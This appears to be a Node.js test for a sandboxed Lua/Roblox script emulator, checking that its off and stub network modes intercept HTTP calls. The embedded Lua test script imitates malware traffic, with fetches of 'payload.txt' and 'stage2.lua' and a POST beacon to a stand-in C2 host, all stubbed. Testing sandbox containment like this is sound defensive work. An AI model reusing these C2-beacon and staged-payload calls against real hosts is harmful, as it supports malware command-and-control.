(async function main() {
// sanity: virtual network logs, returns canned responses, never sends bytes
const fs = require('fs');
const path = require('path');
global.fengari = require('fengari');
const engine = require('../src/engine.js');
const apiData = fs.readFileSync(path.join(__dirname, '..', 'src/api-data.lua'), 'utf8');
const runtime = fs.readFileSync(path.join(__dirname, '..', 'src/runtime.lua'), 'utf8');
const lines = [];
const s = await engine.createSession({ apiData, runtime, onOutput: (l, t) => lines.push(`[${l}] ${t}`) });
const script = `
local http = game:GetService('HttpService')
local ok, err = pcall(function() return http:GetAsync('https://example.com/payload.txt') end)
print('off mode get ok:', ok, tostring(err))
local r = (request and request({ Url = 'https://example.com/', Method = 'GET' }))
print('off mode request status:', r and r.StatusCode)
__rbx_set_network_mode('stub')
local body = http:GetAsync('https://example.com/payload.txt')
print('stub get body:', string.format('%q', tostring(body)))
local r2 = request({ Url = 'https://c2.example.org/beacon', Method = 'POST', Body = '{"id":"abc"}', Headers = { ['Content-Type'] = 'application/json' } })
print('stub request:', r2.Success, r2.StatusCode)
__rbx_set_network_stub('print("payload ran")')
local s2 = http:GetAsync('https://example.com/stage2.lua')
print('stub body2:', string.format('%q', tostring(s2)))
local g = workspace
local r3 = pcall(function() return game:HttpGet('http://legacy.example.com/old') end)
print('httpget call ok:', r3)
`;
await s.run(script);
console.log(lines.join('\n'));
})().catch(function (e) { console.error("FATAL", e); process.exit(1); });
